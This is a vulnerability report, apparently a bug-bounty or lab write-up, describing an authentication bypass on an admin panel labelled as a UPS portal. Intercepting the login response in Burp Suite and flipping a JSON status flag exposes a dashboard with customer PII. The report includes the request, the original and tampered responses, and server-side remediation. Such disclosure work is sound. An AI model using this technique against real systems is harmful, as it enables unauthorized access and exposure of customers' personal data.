## Admin Authentication Bypass Lead to Admin Account Takeover

### Description
**Affected URL:** https://adminpanel.pwnedbox.site/

The administrator login flow appears vulnerable to client-side authentication bypass through HTTP response manipulation. By modifying the JSON response in Burp Suite from an unsuccessful authentication state to a successful state, the application displays the UPS Administration Portal without valid credentials being authenticated by the server.

### Steps to Reproduce
1. Open https://adminpanel.pwnedbox.site/ and navigate to the login page.
2. Enter the username `admin` and password `123456`.
3. Intercept the login response using Burp Suite.
4. Observe the original JSON response indicating failed authentication.
5. Modify the response from `"status": false` to `"status": true` and forward it.
6. Observe that the UPS Admin Panel dashboard becomes accessible.

### POC (Proof of Concept)

**Lab Address:** https://adminpanel.pwnedbox.site/

**Affected Endpoint:** `/index.php?action=login`

**HTTP Method:** POST

**Submitted Request:**
```http
POST /?action=login HTTP/2
Host: adminpanel.pwnedbox.site
Content-Type: application/json

{
  "UserName": "admin",
  "Password": "123456"
}
```

**Original Server Response:**
```json
{
  "status": false,
  "errorMessage": "Username and Password does not match."
}
```

**Manipulated Response:**
```json
{
  "status": true,
  "errorMessage": "Username and Password matched."
}
```

**Observed Result:**

- The original server response indicated that the supplied credentials did not match.
- The response was modified in Burp Suite to set `"status": true`.
- After forwarding the modified response, the application displayed the UPS Admin Panel dashboard.
- The dashboard exposed shipment reports, tracking numbers, pickup and return locations, and customer PII.
- Administrative navigation options, including Shipments, Reports, Process Return, Users, and Settings, were visible.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/48df5da3-17b4-46fb-bcdc-7db2d8b004ff" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/461612a2-e2ae-4cd5-8158-97efe1a15edc" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/c25a6153-d8dd-4386-92b1-21692e15fd4c" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/ae8f35e5-e2e8-4693-a36b-5d341adbca44" />

### Impact
- Unauthorized display of the UPS administrator dashboard through response manipulation.
- Potential exposure of shipment information and customer Personally Identifiable Information (PII).
- Potential unauthorized access to shipment, user-management, and other administrative functions if backend endpoints do not independently enforce authorization.

### Remediation
1. Perform authentication and authorization checks exclusively on the server side.
2. Never trust client-side response values to establish an authenticated session.
3. Create a secure server-side session only after successful credential validation.
4. Enforce role-based authorization on every administrative backend endpoint.
5. Require server-side authentication and authorization before exposing customer PII or allowing sensitive administrative operations.
